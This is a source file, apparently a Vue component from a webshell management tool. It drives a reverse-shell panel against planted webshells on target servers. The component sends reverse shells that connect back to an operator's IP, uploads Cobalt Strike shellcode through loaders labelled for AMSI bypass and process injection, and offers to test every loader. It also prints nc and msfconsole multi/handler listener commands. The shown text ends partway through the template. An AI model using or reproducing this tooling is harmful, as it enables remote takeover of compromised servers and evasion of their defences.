<script setup lang="ts">
import { ChevronDown, ChevronRight, Copy, History, Play, Send, Sparkles, Upload, Zap } from '@lucide/vue'
import { computed, onBeforeUnmount, onMounted, ref, watch } from 'vue'

import { confirmAction } from '../../composables/useConfirm'
import { pickLocalFile } from '../../composables/useLocalFilePicker'
import { useToast } from '../../composables/useToast'
import { api } from '../../lib/api'
import { t } from '../../lib/i18n'
import type { RevShellCategory, RevShellExecuteResult, RevShellGenerateResult, RevShellHistoryEntry, RevShellMethods, RevShellRequest, RevShellTestAllResult } from '../../lib/types'
import { selectedCard } from '../../store'
import Badge from '../ui/Badge.vue'
import AppSelect from '../ui/AppSelect.vue'
import Btn from '../ui/Btn.vue'

const toast = useToast()
const cardName = computed(() => selectedCard.value?.name ?? '')

const ip = ref('')
const port = ref('4444')
const category = ref<RevShellCategory>('normal')
/** CS 上线只使用 raw Shellcode：本机路径（文件选择器）或拖拽 Base64 交给后端上传并内存加载。 */
const csShellcodePath = ref('')
const csShellcodeB64 = ref('')
const csShellcodeDropName = ref('')
const csShellcodeDropSize = ref(0)
const csShellcodeSeq = ref(0)
const csLoader = ref('inproc-pool')
const csDragOver = ref(false)
const hintOpen = ref(false)
const testAllLoading = ref(false)
const testAllResult = ref<RevShellTestAllResult | null>(null)
const csShellcodeName = computed(() => {
  if (csShellcodeB64.value) return csShellcodeDropName.value || 'shellcode.bin'
  const p = csShellcodePath.value.trim()
  return p.split(/[\\/]/).pop() || ''
})
const csShellcodeSelected = computed(() => !!(csShellcodePath.value.trim() || csShellcodeB64.value))
const isCS = computed(() => category.value === 'cs')

const CS_LOADER_IDS = ['inproc-pool', 'inproc-thread', 'ps-obf', 'ps-amsi', 'ps-rx', 'ps-rwx', 'ps-delegate', 'ps-inject', 'exe-inject'] as const
const INPROC_LOADERS = new Set<string>(['inproc-pool', 'inproc-thread'])
const cardIsDotNet = computed(() => /^(ASPX|ASHX|ASMX)$/i.test(selectedCard.value?.type ?? ''))
function csLoaderLabel(id: string): string {
  const key = `rev.cs.loader.${id}`
  const v = t(key)
  return v === key ? id : v
}
/** 进程内加载仅支持 ASPX/ASHX/ASMX（.NET）；Classic ASP/PHP/JSP 只列可用方式，避免选中必报错的加载器。 */
function loaderSupported(id: string): boolean {
  if (!selectedCard.value) return true
  return cardIsDotNet.value || !INPROC_LOADERS.has(id)
}
const csLoaderOptions = computed(() =>
  CS_LOADER_IDS.filter(loaderSupported).map((id) => ({ value: id, label: csLoaderLabel(id) })),
)
watch(
  [cardName, cardIsDotNet],
  () => {
    if (!loaderSupported(csLoader.value)) csLoader.value = 'ps-obf'
  },
  { immediate: true },
)

const method = ref('bash')
const osGroup = ref<'linux' | 'windows'>('linux')
const osTouched = ref(false)
const methodIndex = ref(0)

const cardOS = computed<'linux' | 'windows' | 'unknown'>(() => {
  const c = selectedCard.value
  if (!c) return 'unknown'
  if (/^(ASP|ASPX|ASHX|ASMX)$/i.test(c.type ?? '')) return 'windows'
  const os = (c.os ?? '').trim()
  if (!os) return 'unknown'
  return /win/i.test(os) ? 'windows' : 'linux'
})
/** 选中卡片后 OS 固定跟随卡片，避免在 Windows 卡上生成 Linux 命令。 */
const osLocked = computed(() => !!selectedCard.value && cardOS.value !== 'unknown')
const osUnknown = computed(() => !!selectedCard.value && cardOS.value === 'unknown')

const cardIsPHP = computed(() => /^PHP$/i.test(selectedCard.value?.type ?? ''))
/** 预览在未选卡片时默认按 PHP 生成（与 body() 的默认值一致）。 */
const phpForMsf = computed(() => (selectedCard.value?.type ? cardIsPHP.value : true))

/** 按目标判定自动选 OS / 类别；用户手动改过 OS 就不再覆盖。 */
function applyCardOS(): void {
  if (!osTouched.value || osLocked.value) {
    if (cardOS.value !== 'unknown') osGroup.value = cardOS.value
    method.value = osGroup.value === 'windows' ? 'powershell' : 'bash'
    methodIndex.value = 0
  }
}

const methods = ref<RevShellMethods | null>(null)
const preview = ref('')
const previewLoading = ref(false)
const previewError = ref('')
const execLoading = ref(false)
const execResult = ref<RevShellExecuteResult | null>(null)
const history = ref<RevShellHistoryEntry[]>([])
const historyError = ref('')
const previewMeta = ref<RevShellGenerateResult | null>(null)
const previewKey = ref('')
let previewRequest = 0
let historyRequest = 0
let formVersion = 0
let disposed = false

const csValidation = computed(() => {
  if (!cardName.value) return t('common.pickCard')
  if (!csShellcodeSelected.value) return t('rev.cs.shellcodeRequired')
  return ''
})

async function pickCSShellcode(): Promise<void> {
  const p = await pickLocalFile({ title: t('rev.cs.shellcodePickTitle') })
  if (!p) return
  csShellcodePath.value = p
  csShellcodeB64.value = ''
  csShellcodeDropName.value = ''
  csShellcodeDropSize.value = 0
  ++csShellcodeSeq.value
}

function clearCSShellcode(): void {
  csShellcodePath.value = ''
  csShellcodeB64.value = ''
  csShellcodeDropName.value = ''
  csShellcodeDropSize.value = 0
  ++csShellcodeSeq.value
}

function readFileBase64(file: File): Promise<string> {
  return new Promise((resolve, reject) => {
    const r = new FileReader()
    r.onload = () => {
      const s = typeof r.result === 'string' ? r.result : ''
      const comma = s.indexOf(',')
      if (comma < 0) reject(new Error(t('rev.cs.fileReadFailed')))
      else resolve(s.slice(comma + 1))
    }
    r.onerror = () => reject(r.error ?? new Error(t('rev.cs.fileReadFailed')))
    r.readAsDataURL(file)
  })
}

function onCSDragOver(ev: DragEvent): void {
  if (!isCS.value || !Array.from(ev.dataTransfer?.types ?? []).includes('Files')) return
  ev.preventDefault()
  if (ev.dataTransfer) ev.dataTransfer.dropEffect = 'copy'
  csDragOver.value = true
}

function onCSDragLeave(ev: DragEvent): void {
  if (!isCS.value) return
  const el = ev.currentTarget as HTMLElement | null
  if (!ev.relatedTarget || !el?.contains(ev.relatedTarget as Node)) csDragOver.value = false
}

async function onCSDrop(ev: DragEvent): Promise<void> {
  if (!isCS.value) return
  ev.preventDefault()
  csDragOver.value = false
  const file = ev.dataTransfer?.files?.[0]
  if (!file) return
  if (file.size <= 0) {
    previewError.value = t('rev.cs.shellcodeEmpty')
    return
  }
  if (file.size > 4 * 1024 * 1024) {
    previewError.value = t('rev.cs.shellcodeTooLarge')
    return
  }
  try {
    const b64 = await readFileBase64(file)
    if (!b64) throw new Error(t('rev.cs.fileReadFailed'))
    csShellcodePath.value = ''
    csShellcodeB64.value = b64
    csShellcodeDropName.value = file.name || 'shellcode.bin'
    csShellcodeDropSize.value = file.size
    ++csShellcodeSeq.value
    previewError.value = ''
  } catch (e) {
    previewError.value = e instanceof Error ? e.message : t('rev.cs.fileReadFailed')
  }
}

function errorMessage(err: unknown): string {
  if (err instanceof Error) return err.name === 'AbortError' ? t('rev.err.timeout') : err.message
  return t('rev.err.unknown')
}

const normalMethods = computed(() => (osGroup.value === 'windows' ? ['powershell', 'php', 'python', 'nc'] : ['bash', 'php', 'python', 'nc']))
const obfuscationList = computed(() => (osGroup.value === 'windows' ? (methods.value?.windows ?? []) : (methods.value?.linux ?? [])))

// RB10：逐方法说明文案（与名称同序，来自 /api/reverse-shell/methods）
const obfuscationDescriptions = computed(() =>
  osGroup.value === 'windows' ? (methods.value?.windowsDescriptions ?? []) : (methods.value?.linuxDescriptions ?? []),
)
const currentMethodDesc = computed(() => obfuscationDescriptions.value[methodIndex.value] ?? '')

// 监听端命令（本机执行）：普通/伪装类别用 nc，MSF 类别给 multi/handler 一行命令。
const listener = computed(() => {
  const p = Number.parseInt(port.value || '4444', 10) || 4444
  const lhost = ip.value.trim() || '<你的IP>'
  if (category.value === 'msf') {
    const payload = phpForMsf.value ? 'php/meterpreter/reverse_tcp' : 'generic/shell_reverse_tcp'
    return `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD ${payload}; set LHOST ${lhost}; set LPORT ${p}; run"`
  }
  return `nc -lvnp ${p}`
})

function copyListener(): void {
  void navigator.clipboard.writeText(listener.value).then(() => toast.ok(t('rev.toast.copied')))
}

const hint = computed(() => {
  if (category.value === 'obfuscated') {
    return t('rev.hint.obfuscated', { os: osGroup.value === 'windows' ? 'Windows' : 'Linux' })
  }
  if (category.value === 'msf') {
    return t(phpForMsf.value ? 'rev.hint.msf.php' : 'rev.hint.msf.shell')
  }
  return t(`rev.hint.${category.value}`)
})

// 说明里的 [IP] / [端口] 一类占位符跟着上面的监听地址走，省得手动改。
const hintFilled = computed(() => {
  let s = hint.value
  const a = ip.value.trim()
  const p = port.value.trim()
  if (a) s = s.replace(/\[(?:IP|你的IP|your IP)\]/g, a)
  if (p) s = s.replace(/\[(?:端口|port|PORT)\]/g, p)
  return s
})

/**
 * 从命令说明里抽出「可以直接执行」的行：
 *  - MSF：去掉 `msf6 ... >` 提示符，只留 use/set/exploit；
 *  - 普通反弹：保留 bash / powershell 等命令行；
 *  - CS / 混淆类没有可执行命令时返回空数组。
 * 复制时只复制这些行，粘到 msf / shell 里即可按顺序执行。
 */
function extractCommands(text: string): string[] {
  const out: string[] = []
  for (const raw of text.split('\n')) {
    const line = raw.replace(/\s+$/, '')
    const msf = /^\s*msf6[^>]*>\s*(.+)$/i.exec(line)
    if (msf) {
      const cmd = msf[1].trim()
      if (cmd) out.push(cmd)
      continue
    }
    const shell =
      /^\s{2,}((?:bash|sh|nc|ncat|socat|python[\d.]*|perl|ruby|php|powershell|cmd(?:\.exe)?|mshta|rundll32|certutil|regsvr32|msbuild|wscript|cscript|node)\b.*)$/i.exec(
        line,
      )
    if (shell) out.push(shell[1].trim())
  }
  return out
}

const hintCommands = computed(() => extractCommands(hintFilled.value))

const cats = computed<{ id: string; label: string }[]>(() => [
  { id: 'normal', label: t('rev.cat.normal') },
  { id: 'msf', label: t('rev.cat.msf') },
  { id: 'cs', label: t('rev.cat.cs') },
  { id: 'obfuscated', label: t('rev.cat.obfuscated') },
])

function body(): RevShellRequest {
  if (isCS.value) {
    const b: RevShellRequest = { name: cardName.value, category: 'cs', csLoader: csLoader.value }
    if (csShellcodeB64.value) {
      b.csShellcodeB64 = csShellcodeB64.value
      b.csShellcodeName = csShellcodeDropName.value || 'shellcode.bin'
    } else {
      b.csShellcodePath = csShellcodePath.value.trim()
    }
    return b
  }
  const b: RevShellRequest = {
    name: cardName.value,
    ip: ip.value,
    port: port.value,
    category: category.value,
    os: osGroup.value,
    method: category.value === 'obfuscated' ? osGroup.value : method.value,
    type: selectedCard.value?.type ?? 'PHP',
  }
  if (category.value === 'obfuscated') {
    b.methodIndex = methodIndex.value
    // RB9：混淆类把方法名一起带上，历史回填时能恢复具体手法
    b.methodName = obfuscationList.value[methodIndex.value] ?? ''
  } else {
    b.methodName = method.value
  }
  return b
}

const formKey = computed(() => {
  // 拖拽导入时 body() 带大段 Base64，formKey 只记长度与序号，避免反复序列化大字符串。
  const form = isCS.value
    ? {
        name: cardName.value,
        category: 'cs',
        csLoader: csLoader.value,
        csShellcodePath: csShellcodePath.value.trim(),
        csShellcodeB64Len: csShellcodeB64.value.length,
        csShellcodeSeq: csShellcodeSeq.value,
      }
    : body()
  return JSON.stringify([
    form, selectedCard.value?.id, selectedCard.value?.url,
    selectedCard.value?.type, selectedCard.value?.os, selectedCard.value?.encryptor,
  ])
})
const csPreviewReady = computed(() => !csValidation.value && previewMeta.value?.success === true && previewKey.value === formKey.value)

async function loadMethods(): Promise<void> {
  methods.value = await api.revshellMethods()
}

async function loadHistory(restore = false, initialVersion = formVersion): Promise<void> {
  const id = ++historyRequest
  try {
    const h = await api.revshellHistory()
    if (disposed || id !== historyRequest) return
    if (h?.success !== true || !Array.isArray(h.entries)) throw new Error(t('rev.err.response'))
    history.value = h.entries.filter((entry) => entry.type.toLowerCase() !== 'cs')
    historyError.value = ''
    if (restore && initialVersion === formVersion && h.last) useHistory(h.last)
  } catch (err) {
    if (!disposed && id === historyRequest) historyError.value = errorMessage(err)
  }
}

async function generate(): Promise<void> {
  if (osUnknown.value) {
    previewError.value = '目标系统未知，请先在卡片上执行“测试连接”'
    return
  }
  const validation = isCS.value ? csValidation.value : !ip.value.trim() ? t('rev.toast.ipRequired') : ''
  if (validation) {
    previewError.value = validation
    return
  }
  const key = formKey.value
  const request = body()
  const id = ++previewRequest
  previewLoading.value = true
  previewError.value = ''
  preview.value = ''
  previewMeta.value = null
  try {
    const res = await api.revshellGenerate(request)
    if (disposed || id !== previewRequest || key !== formKey.value) return
    if (typeof res?.success !== 'boolean') throw new Error(t('rev.err.response'))
    if (!res.success) throw new Error(res.message || t('rev.err.unknown'))
    if (typeof res.command !== 'string' || !res.command.trim()) throw new Error(t('rev.err.response'))
    if (request.category === 'cs' && (typeof res.command !== 'string' || !res.command.trim() || res.osDetected !== 'windows' || typeof res.interpreter !== 'string' || !res.interpreter)) {
      throw new Error(t('rev.err.response'))
    }
    preview.value = res.command
    previewMeta.value = res
    previewKey.value = key
  } catch (err) {
    if (!disposed && id === previewRequest && key === formKey.value) previewError.value = errorMessage(err)
  } finally {
    if (id === previewRequest) previewLoading.value = false
  }
}

let previewTimer: number | undefined
watch(formKey, () => {
  ++formVersion
  ++previewRequest
  preview.value = ''
  previewKey.value = ''
  previewMeta.value = null
  previewError.value = ''
  previewLoading.value = false
  execResult.value = null
  testAllResult.value = null
  if (previewTimer !== undefined) window.clearTimeout(previewTimer)
  previewTimer = undefined
  if (!isCS.value && ip.value.trim()) {
    previewTimer = window.setTimeout(() => {
      previewTimer = undefined
      void generate()
    }, 400)
  }
}, { flush: 'sync' })

async function execute(): Promise<void> {
  if (!cardName.value || execLoading.value) return
  if (isCS.value && !csPreviewReady.value) {
    previewError.value = csValidation.value || t('rev.cs.previewRequired')
    return
  }
  const request = body()
  const key = formKey.value
  const version = formVersion
  execLoading.value = true
  execResult.value = null
  try {
    if (request.category === 'cs') {
      const size = previewMeta.value?.shellcodeSize ? ` (${previewMeta.value.shellcodeSize} B)` : ''
      const confirmed = await confirmAction(t('rev.cs.confirm', {
        name: request.name,
        os: previewMeta.value?.osDetected ?? '',
        interpreter: previewMeta.value?.interpreter ?? '',
        loader: csLoaderLabel(previewMeta.value?.loader ?? csLoader.value),
        shellcode: `${previewMeta.value?.shellcodeName ?? csShellcodeName.value}${size}`,
        remotePath: previewMeta.value?.remotePath ?? '',
      }), { title: t('rev.cs.confirmTitle'), okText: t('rev.send') })
      if (!confirmed || disposed) return
      if (version !== formVersion || key !== formKey.value) {
        toast.info(t('rev.cs.changed'))
        return
      }
    }
    const res = await api.revshellExecute(request)
    if (disposed || version !== formVersion || key !== formKey.value) return
    if (typeof res?.success !== 'boolean' || typeof res.message !== 'string' || (res.rawResponse !== undefined && typeof res.rawResponse !== 'string')) {
      throw new Error(t('rev.err.response'))
    }
    execResult.value = res
    if (res.success && request.category !== 'cs') void loadHistory()
  } catch (err) {
    if (!disposed && version === formVersion && key === formKey.value) {
      execResult.value = {
        success: false,
        deliveryState: 'unknown',
        message: `${t('rev.err.deliveryUnknown')} ${errorMessage(err)}`,
      }
    }
  } finally {
    execLoading.value = false
  }
}

async function testAll(): Promise<void> {
  if (!cardName.value || testAllLoading.value || execLoading.value) return
  if (csValidation.value) {
    previewError.value = csValidation.value
    return
  }
  const key = formKey.value
  const request = body()
  const confirmed = await confirmAction(t('rev.cs.testAllConfirm', {
    name: request.name,
    count: csLoaderOptions.value.length,
  }), { title: t('rev.cs.testAllTitle'), okText: t('rev.send') })
  if (!confirmed || disposed) return
  testAllLoading.value = true
  testAllResult.value = null
  previewError.value = ''
  try {
    const res = await api.revshellTestAll(request)
    if (disposed || key !== formKey.value) return
    if (typeof res?.success !== 'boolean' || !Array.isArray(res.attempts)) throw new Error(t('rev.err.response'))
    testAllResult.value = res
    if (res.success) {
      toast.ok(t('rev.cs.testAllOk', { loader: csLoaderLabel(res.loader ?? '') }), res.message ?? '')
    } else {
      toast.info(t('rev.cs.testAllFailTitle'), res.message ?? '')
    }
  } catch (err) {
    if (!disposed && key === formKey.value) previewError.value = errorMessage(err)
  } finally {
    testAllLoading.value = false
  }
}

function useHistory(h: RevShellHistoryEntry): void {
  const cat = (h.type ?? '').toLowerCase()
  if (cat !== 'normal' && cat !== 'msf' && cat !== 'obfuscated') return
  ip.value = h.ip
  port.value = h.port
  category.value = cat
  const m = h.method ?? ''
  if (m && cat === 'obfuscated') {
    const idx = obfuscationList.value.indexOf(m)
    if (idx >= 0) methodIndex.value = idx
    else {
      const other = osGroup.value === 'linux' ? 'windows' : 'linux'
      const list = other === 'windows' ? methods.value?.windows : methods.value?.linux
      const otherIndex = list?.indexOf(m) ?? -1
      if (otherIndex >= 0) {
        osGroup.value = other
        methodIndex.value = otherIndex
      }
    }
  } else if (m) {
    method.value = m
  }
}

function copyPreview(): void {
  copyText(preview.value)
}

function copyHint(): void {
  copyText(hintFilled.value)
}

function copyText(text: string): void {
  if (!text.trim()) return
  void navigator.clipboard.writeText(text)
    .then(() => toast.ok(t('rev.toast.cmdCopied')))
    .catch(() => toast.info(t('sidebar.toast.clipboardDenied')))
}

function copyHintCommands(): void {
  copyText(hintCommands.value.join('\n'))
}

function pickCategory(id: string): void {
  category.value = id as RevShellCategory
  hintOpen.value = false
  csDragOver.value = false
  testAllResult.value = null
}

watch(osGroup, () => {
  methodIndex.value = 0
  method.value = osGroup.value === 'windows' ? 'powershell' : 'bash'
}, { flush: 'sync' })
// 卡片信息（OS 指纹等）是异步补全的，到位后重新判定一次
watch([cardOS, cardIsPHP], applyCardOS)
watch(cardName, () => {
  csShellcodePath.value = ''
  csShellcodeB64.value = ''
  csShellcodeDropName.value = ''
  csShellcodeDropSize.value = 0
  ++csShellcodeSeq.value
  csDragOver.value = false
  hintOpen.value = false
  testAllResult.value = null
  osTouched.value = false
  applyCardOS()
})

onMounted(async () => {
  applyCardOS()
  const initialVersion = formVersion
  await loadMethods()
  if (!disposed) await loadHistory(true, initialVersion)
})

onBeforeUnmount(() => {
  disposed = true
  ++previewRequest
  ++historyRequest
  if (previewTimer !== undefined) window.clearTimeout(previewTimer)
})
</script>

<template>
  <div
    class="flex h-full min-h-0 flex-col"
    @dragover="onCSDragOver"
    @dragleave="onCSDragLeave"
    @drop="onCSDrop"
  >
    <div class="flex h-10 shrink-0 items-center gap-2 border-b border-line px-3">
      <Zap class="size-3.5 text-ink-3" />
      <span class="text-[12px] font-medium">{{ t('rev.title') }}</span>
      <span v-if="cardName" class="text-[11px] text-ink-3">@ {{ cardName }}</span>
      <Badge v-else tone="warn">{{ t('common.noCard') }}</Badge>
      <span class="flex-1" />
      <span class="text-[10.5px] text-ink-3">{{ t(isCS ? 'rev.cs.note' : 'rev.note') }}</span>
    </div>

    <div class="min-h-0 flex-1 overflow-y-auto p-3">
      <div class="grid grid-cols-1 gap-3 xl:grid-cols-[minmax(0,1fr)_300px]">
        <div class="rounded-lg border border-line bg-app p-3">
          <!-- 类别：tab 切换；MSF 对 PHP 用 meterpreter，其它语言用原生 shell_reverse_tcp -->
          <div class="flex flex-wrap items-center gap-1 border-b border-line pb-2">
            <button
              v-for="c in cats"
              :key="c.id"
              class="rounded-md px-2.5 py-1 text-[11.5px] transition-colors"
              :class="category === c.id ? 'bg-accent text-accent-ink' : 'text-ink-2 hover:bg-hover'"
              @click="pickCategory(c.id)"
            >
              {{ c.label }}
            </button>
          </div>

          <div
            v-if="isCS"
            class="mt-2.5 space-y-2 rounded-lg border border-dashed p-2.5 transition-colors"
            :class="csDragOver ? 'border-accent bg-accent/8' : 'border-line bg-app'"
          >
            <div>
              <span class="mb-1 block text-[11px] font-medium text-ink-2">{{ t('rev.cs.shellcodeFile') }}</span>
              <div class="flex flex-wrap items-center gap-2">
                <Btn variant="soft" size="sm" @click="pickCSShellcode">
                  <Upload class="size-3" />{{ t('rev.cs.pickShellcode') }}
                </Btn>
                <code v-if="csShellcodeName" class="min-w-0 flex-1 truncate font-mono text-[11px] text-ink" :title="csShellcodePath || csShellcodeName">
                  {{ csShellcodeName }}<span v-if="csShellcodeDropSize" class="text-ink-3"> · {{ csShellcodeDropSize }} B</span>
                </code>
                <span v-else class="flex-1 text-[11px] text-ink-3">{{ t('rev.cs.noShellcode') }}</span>
                <Btn v-if="csShellcodeSelected" variant="ghost" size="sm" @click="clearCSShellcode">{{ t('rev.cs.clearShellcode') }}</Btn>
              </div>
            </div>
            <p class="text-[11px] leading-[1.6] text-ink-3">{{ t('rev.cs.shellcodeHint') }}</p>
            <p v-if="csDragOver" class="text-[11px] font-medium text-accent">{{ t('rev.cs.dropNow') }}</p>
            <label class="block">
              <span class="mb-1 block text-[11px] font-medium text-ink-2">{{ t('rev.cs.loader') }}</span>
              <AppSelect
                v-model="csLoader"
                :options="csLoaderOptions"
                class="h-7.5 w-full rounded-md border border-line bg-surface px-2 text-[11.5px] outline-none focus:border-accent/40"
              />
              <span class="mt-1 block text-[10.5px] leading-[1.6] text-ink-3">{{ t('rev.cs.loaderHint') }}</span>
            </label>
            <div class="flex flex-wrap items-center gap-2">
              <Btn
                variant="soft"
                size="sm"
                :loading="testAllLoading"
                :disabled="!cardName || !!csValidation || execLoading || previewLoading"
                @click="testAll"
              >
                <Zap class="size-3" />{{ t('rev.cs.testAll') }}
              </Btn>
              <span class="text-[10.5px] leading-[1.5] text-ink-3">{{ t('rev.cs.testAllHint', { count: csLoaderOptions.length }) }}</span>
            </div>
            <p v-if="csValidation" class="text-[11px] text-warn">{{ csValidation }}</p>
            <p v-else-if="!csPreviewReady" class="text-[11px] text-ink-3">{{ t('rev.cs.previewRequired') }}</p>
            <div v-if="previewMeta" class="flex flex-wrap items-center gap-2 text-[11px] text-ink-2">
              <span>{{ t('rev.cs.target') }}: {{ previewMeta.osDetected }}</span>
              <Badge tone="muted">{{ previewMeta.interpreter }}</Badge>
              <Badge tone="ok">{{ csLoaderLabel(previewMeta.loader ?? csLoader) }}</Badge>
            </div>
            <p v-if="previewMeta?.remotePath" class="font-mono text-[10.5px] break-all text-ink-3">
              {{ t('rev.cs.remotePath', { path: previewMeta.remotePath }) }}
            </p>
          </div>

          <div v-else class="mt-2.5 grid grid-cols-2 gap-2.5">
            <label class="block">
              <span class="mb-1 block text-[11px] font-medium text-ink-2">{{ t('rev.ip') }}</span>
              <input v-model="ip" :placeholder="t('rev.ipPlaceholder')" class="h-7.5 w-full rounded-md border border-line bg-surface px-2.5 font-mono text-[12px] outline-none focus:border-accent/40" />
            </label>
            <label class="block">
              <span class="mb-1 block text-[11px] font-medium text-ink-2">{{ t('rev.port') }}</span>
              <input v-model="port" class="h-7.5 w-full rounded-md border border-line bg-surface px-2.5 font-mono text-[12px] outline-none focus:border-accent/40" />
            </label>
            <label class="block">
              <span class="mb-1 block text-[11px] font-medium text-ink-2">{{ t('rev.os') }} · {{ t('rev.osDetected', { os: cardOS === 'windows' ? 'Windows' : 'Linux' }) }}</span>
              <AppSelect
                v-model="osGroup"
                :options="[{ value: 'linux', label: 'Linux' }, { value: 'windows', label: 'Windows' }]"
                :disabled="osLocked"
                class="h-7.5 w-full rounded-md border border-line bg-surface px-2 text-[12px] outline-none"
                @update:model-value="osTouched = true"
              />
            </label>
            <label v-if="category === 'normal'" class="block">
              <span class="mb-1 block text-[11px] font-medium text-ink-2">{{ t('rev.method') }}</span>
              <AppSelect
                v-model="method"
                :options="normalMethods.map((m) => ({ value: m, label: m }))"
                class="h-7.5 w-full rounded-md border border-line bg-surface px-2 font-mono text-[12px] outline-none"
              />
            </label>
            <label v-if="category === 'obfuscated'" class="block col-span-2">
              <span class="mb-1 block text-[11px] font-medium text-ink-2">{{ t('rev.methodObf') }}</span>
              <AppSelect
                v-model="methodIndex"
                :options="obfuscationList.map((m, i) => ({ value: i, label: i + 1 + '. ' + m }))"
                class="h-7.5 w-full rounded-md border border-line bg-surface px-2 text-[12px] outline-none"
              />
              <!-- RB10：逐方法说明（对齐 Java ObfuscatedReverseShellDialog 的方法说明） -->
              <p v-if="currentMethodDesc" class="mt-1 text-[10.5px] leading-[1.6] text-ink-3">{{ currentMethodDesc }}</p>
            </label>
          </div>

          <!-- RB3：按类别渲染命令说明（对齐 Java ReverseShellPanel 的「命令说明」区）；默认折叠 -->
          <div class="mt-2.5 rounded-lg border border-line bg-surface p-2.5">
            <div class="flex items-center gap-2">
              <button
                type="button"
                class="flex min-w-0 flex-1 items-center gap-1.5 text-left text-[11.5px] font-medium text-ink-2"
                :aria-expanded="hintOpen"
                @click="hintOpen = !hintOpen"
              >
                <ChevronDown v-if="hintOpen" class="size-3.5 shrink-0 text-ink-3" />
                <ChevronRight v-else class="size-3.5 shrink-0 text-ink-3" />
                <span class="truncate">{{ t('rev.hintTitle') }}</span>
              </button>
              <Btn variant="ghost" size="sm" @click="copyHint"><Copy class="size-3" />{{ t('rev.copyNotes') }}</Btn>
            </div>
            <pre v-if="hintOpen" class="mt-1.5 font-mono text-[11px] leading-[1.65] whitespace-pre-wrap text-ink-2">{{ hintFilled }}</pre>
          </div>

          <!-- 可执行命令：只列命令本身（去掉 MSF 提示符/说明文字），
               每行可单独复制，也可一次性复制全部后粘到 msf/shell 顺序执行。 -->
          <div v-if="hintCommands.length" class="mt-2 rounded-lg border border-line bg-app p-2.5">
            <div class="mb-1 flex items-center gap-2">
              <span class="flex-1 text-[11.5px] font-medium text-ink-2">{{ t('rev.cmdTitle') }}</span>
              <Btn variant="soft" size="sm" @click="copyHintCommands">
                <Copy class="size-3" />{{ t('rev.copyCommands') }}
              </Btn>
            </div>
            <div
              v-for="(cmd, i) in hintCommands"
              :key="i"
              class="group/cmd flex items-center gap-2 rounded px-1.5 py-1 transition-colors hover:bg-hover"
            >
              <span class="w-4 shrink-0 text-right text-[10px] text-ink-3 nums">{{ i + 1 }}</span>
              <code class="min-w-0 flex-1 truncate font-mono text-[11px] text-ink" :title="cmd">{{ cmd }}</code>
              <button
                class="shrink-0 rounded p-1 text-ink-3 opacity-0 transition-opacity group-hover/cmd:opacity-100 hover:bg-hover hover:text-ink"
                :title="t('rev.copy')"
                @click="copyText(cmd)"
              >
                <Copy class="size-3" />
              </button>
            </div>
          </div>

          <div v-if="!isCS" class="mt-2 flex items-center gap-2 rounded-md border border-line bg-app px-2.5 py-1.5">
            <span class="shrink-0 text-[10.5px] text-ink-3">{{ t('rev.listener') }}</span>
            <code class="min-w-0 flex-1 truncate font-mono text-[10.5px] text-ink-2" :title="listener">{{ listener }}</code>
            <Btn variant="ghost" size="sm" @click="copyListener"><Copy class="size-3" />{{ t('rev.copyListener') }}</Btn>
          </div>

          <div class="mt-3 flex items-center gap-2">
            <Btn variant="outline" size="sm" :loading="previewLoading" :disabled="execLoading || testAllLoading || (isCS && !!csValidation)" @click="generate">
              <Sparkles class="size-3" />{{ t('rev.preview') }}
            </Btn>
            <Btn variant="primary" size="sm" :loading="execLoading" :disabled="!cardName || testAllLoading || (isCS && !csPreviewReady)" @click="execute">
              <Send class="size-3" />{{ t('rev.send') }}
            </Btn>
            <span class="flex-1" />
            <Btn v-if="preview" variant="ghost" size="sm" @click="copyPreview"><Copy class="size-3" />{{ t('rev.copy') }}</Btn>
          </div>

          <textarea
            v-if="preview"
            :value="preview"
            :aria-label="t('rev.preview')"
            readonly
            :rows="isCS ? 9 : 10"
            spellcheck="false"
            class="mt-3 w-full resize-y rounded-lg border border-line bg-term p-3 font-mono text-[11.5px] leading-[1.6] text-term-ink outline-none"
          />

          <!-- RB11：预览错误分类提示 -->
          <div
            v-if="previewError"
            class="mt-3 rounded-lg border border-warn/40 bg-warn/8 px-3 py-2 text-[11.5px] text-warn"
          >
            {{ previewError }}
          </div>

          <div
            v-if="execResult"
            role="status"
            class="mt-3 rounded-lg border px-3 py-2 text-[11.5px]"
            :class="execResult.deliveryState === 'unknown' || (isCS && execResult.success) ? 'border-warn/40 bg-warn/8 text-warn' : execResult.success ? 'border-ok/40 bg-ok/8 text-ok' : 'border-danger/40 bg-danger/8 text-danger'"
          >
            <p v-if="isCS && execResult.success" class="mb-1 font-medium">{{ t('rev.cs.responded') }}</p>
            <p>{{ execResult.message }}<span v-if="execResult.statusCode" class="text-ink-3"> · HTTP {{ execResult.statusCode }}</span></p>
            <details v-if="execResult.rawResponse" open class="mt-2 text-ink-2">
              <summary class="cursor-pointer">{{ t('rev.rawResponse') }}</summary>
              <pre class="mt-1 max-h-64 overflow-auto whitespace-pre-wrap break-words rounded bg-term p-2 font-mono text-term-ink">{{ execResult.rawResponse }}</pre>
            </details>
            <details v-if="execResult.sentCommand" class="mt-2 text-ink-2">
              <summary class="cursor-pointer">{{ t('rev.cs.sentCommand') }}</summary>
              <pre class="mt-1 max-h-48 overflow-auto whitespace-pre-wrap break-words font-mono">{{ execResult.sentCommand }}</pre>
            </details>
          </div>

          <div v-if="testAllResult" class="mt-3 rounded-lg border border-line bg-app p-2.5 text-[11px]">
            <div class="mb-1 flex items-center gap-2">
              <span class="font-medium" :class="testAllResult.success ? 'text-ok' : 'text-warn'">
                {{ testAllResult.success ? t('rev.cs.testAllSuccess', { loader: csLoaderLabel(testAllResult.loader ?? '') }) : t('rev.cs.testAllNone') }}
              </span>
              <span v-if="testAllResult.message" class="min-w-0 flex-1 truncate text-ink-3" :title="testAllResult.message">{{ testAllResult.message }}</span>
            </div>
            <div
              v-for="(a, i) in testAllResult.attempts ?? []"
              :key="i"
              class="flex items-start gap-2 rounded px-1 py-1"
            >
              <span class="w-4 shrink-0 pt-0.5 text-right text-ink-3 nums">{{ i + 1 }}</span>
              <Badge :tone="a.skipped ? 'muted' : a.success ? 'ok' : 'danger'">{{ a.skipped ? t('rev.cs.testAllSkip') : a.success ? t('rev.cs.testAllPass') : t('rev.cs.testAllFail') }}</Badge>
              <span class="min-w-0 flex-1">
                <span class="font-medium text-ink">{{ csLoaderLabel(a.loader ?? '') }}</span>
                <span v-if="a.elapsedMs != null" class="text-ink-3"> · {{ a.elapsedMs }} ms</span>
                <span class="block break-all leading-[1.5] text-ink-3">{{ a.message }}</span>
              </span>
            </div>
          </div>
        </div>

